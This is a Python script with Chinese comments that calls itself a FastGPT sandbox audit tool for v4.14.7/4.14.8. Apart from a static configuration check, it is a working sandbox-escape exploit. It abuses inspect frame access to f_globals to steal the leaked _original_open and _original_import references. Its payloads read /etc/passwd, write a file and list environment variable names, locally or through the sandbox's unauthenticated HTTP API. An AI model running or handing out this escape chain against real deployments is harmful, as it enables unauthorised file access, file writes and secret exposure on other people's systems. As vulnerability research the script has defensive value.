#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fastgpt-sandbox-audit.py — FastGPT Python 沙箱逃逸链审计工具
适用版本: v4.14.7 / v4.14.8 / main
检测链: inspect 黑名单遗漏 -> f_back.f_globals 属性表遗漏 -> _original_open/_original_import 引用泄露
用法:
  python3 fastgpt-sandbox-audit.py --check                     # 静态检测 worker.py 防护配置
  python3 fastgpt-sandbox-audit.py --exploit                   # 对真实 worker.py 跑完整逃逸链(读 /etc/passwd + 写文件)
  python3 fastgpt-sandbox-audit.py --dump                      # 导出环境变量(前 20 个 key)
  python3 fastgpt-sandbox-audit.py --http http://sandbox:3000  # 通过 HTTP API 对远程 sandbox 打逃逸链(默认无认证)
  python3 fastgpt-sandbox-audit.py --worker /path/to/worker.py # 指定 worker 路径(默认 ./worker.py)
"""
import json
import os
import re
import subprocess
import sys
import urllib.request

WORKER_PATH = "./worker.py"
TIMEOUT_MS = 15000


def parse_args():
    args = sys.argv[1:]
    mode = "check"
    if "--check" in args:
        mode = "check"
    elif "--exploit" in args:
        mode = "exploit"
    elif "--dump" in args:
        mode = "dump"
    elif "--http" in args:
        mode = "http"
    if "--worker" in args:
        idx = args.index("--worker")
        if idx + 1 < len(args):
            global WORKER_PATH
            WORKER_PATH = args[idx + 1]
    return mode


def check_worker(path):
    """静态检查 worker.py 的防护配置, 输出风险项"""
    if not os.path.exists(path):
        print(f"[!] worker 文件不存在: {path}")
        return 1
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        src = f.read()

    findings = []
    # 1. 黑名单是否包含 inspect
    if "inspect" in src:
        m = re.search(r"_DANGEROUS_STDLIB\s*=\s*frozenset\(\{([^}]*)\}", src)
        if m:
            block = m.group(1)
            if "inspect" in block:
                findings.append(("[安全]", "inspect 已在黑名单"))
            else:
                findings.append(("[风险]", "inspect 不在 _DANGEROUS_STDLIB 黑名单 -> 可 import"))
        else:
            findings.append(("[风险]", "未找到 _DANGEROUS_STDLIB 黑名单定义"))

    # 2. AST 检查是否拦截 f_globals
    if "_validate_user_code" in src:
        if "f_globals" in src.split("_validate_user_code")[1].split("def ")[0] + \
           (src.split("_validate_user_code")[1][:2000]):
            findings.append(("[安全]", "AST 检查包含 f_globals 拦截"))
        else:
            findings.append(("[风险]", "AST 检查未拦截 f_globals 属性"))

    # 3. 原始引用是否泄露到模块全局
    for ref in ["_original_open", "_original_import", "_original_os_functions"]:
        if re.search(rf"^{ref}\s*=", src, re.M):
            findings.append(("[风险]", f"模块全局暴露 {ref} -> 可被 f_globals 窃取"))

    # 4. seccomp / chroot 兜底检测
    if "seccomp" in src or "SYS_FCNTL" in src:
        findings.append(("[安全]", "存在 seccomp 配置"))
    else:
        findings.append(("[提示]", "worker.py 无 seccomp (4.14.8+ 纯 Python 防护)"))

    print("=== fastgpt-sandbox-audit: 防护配置检查 ===")
    for tag, msg in findings:
        print(f"{tag} {msg}")
    return 0


def run_payload(code):
    """向真实 worker.py 通过 stdin JSON 协议提交任务"""
    if not os.path.exists(WORKER_PATH):
        print(f"[!] worker 文件不存在: {WORKER_PATH}")
        sys.exit(1)
    proc = subprocess.Popen(
        [sys.executable, WORKER_PATH],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
        text=True
    )
    init = json.dumps({"type": "init", "allowedModules": [], "requestLimits": {}})
    proc.stdin.write(init + "\n")
    proc.stdin.flush()
    ready = proc.stdout.readline().strip()
    task = json.dumps({"type": "task", "code": code, "variables": {}, "timeoutMs": TIMEOUT_MS})
    proc.stdin.write(task + "\n")
    proc.stdin.flush()
    result = proc.stdout.readline().strip()
    proc.stdin.close()
    try:
        proc.wait(timeout=TIMEOUT_MS / 1000 + 5)
    except subprocess.TimeoutExpired:
        proc.kill()
    return ready, result


def exploit():
    """完整逃逸链: 读 /etc/passwd + 写文件"""
    code = """
import inspect
g = inspect.currentframe().f_back.f_globals
f = g['_original_open']('/etc/passwd')
data = f.read()
f.close()
w = g['_original_open']('/tmp/pwned_by_audit.txt', 'w')
w.write('pwned')
w.close()
def main(v):
    return 'READ: ' + data[:120] + ' | WRITE: ok'
"""
    ready, result = run_payload(code)
    print("=== fastgpt-sandbox-audit: 逃逸链验证 ===")
    print("READY:", ready)
    print("RESULT:", result[:400])
    return 0


def dump_env():
    """导出环境变量"""
    code = """
import inspect
g = inspect.currentframe().f_back.f_globals
imp = g['_original_import']
os = imp('os')
def main(v):
    return 'ENV: ' + str(sorted(os.environ.keys())[:20])
"""
    ready, result = run_payload(code)
    print("=== fastgpt-sandbox-audit: 环境变量导出 ===")
    print("READY:", ready)
    print("RESULT:", result[:400])
    return 0


def http_exploit(base_url):
    """通过 sandbox HTTP API 打逃逸链（POST /sandbox/python，默认无认证）"""
    if not base_url.startswith("http"):
        base_url = "http://" + base_url
    url = base_url.rstrip("/") + "/sandbox/python"
    payload = """
import inspect
g = inspect.currentframe().f_back.f_globals
f = g['_original_open']('/etc/passwd')
data = f.read()
f.close()
def main(v):
    return data[:200]
"""
    body = json.dumps({"code": payload, "variables": {}, "timeoutMs": TIMEOUT_MS}).encode()
    req = urllib.request.Request(url, data=body, headers={"Content-Type": "application/json"})
    print(f"=== fastgpt-sandbox-audit: HTTP 逃逸链验证 ({url}) ===")
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT_MS / 1000 + 5) as resp:
            raw = resp.read().decode()
        try:
            d = json.loads(raw)
            if d.get("success"):
                print("SUCCESS:", str(d["data"].get("codeReturn"))[:200])
            else:
                print("FAILED:", d.get("message"))
        except Exception:
            print("RAW:", raw[:300])
    except Exception as e:
        print("HTTP ERROR:", e)
        return 1
    return 0


if __name__ == "__main__":
    mode = parse_args()
    if mode == "check":
        sys.exit(check_worker(WORKER_PATH))
    elif mode == "exploit":
        sys.exit(exploit())
    elif mode == "dump":
        sys.exit(dump_env())
    elif mode == "http":
        args = sys.argv[1:]
        idx = args.index("--http")
        base = args[idx + 1] if idx + 1 < len(args) else "http://localhost:3000"
        sys.exit(http_exploit(base))
    else:
        print(__doc__)
        sys.exit(1)
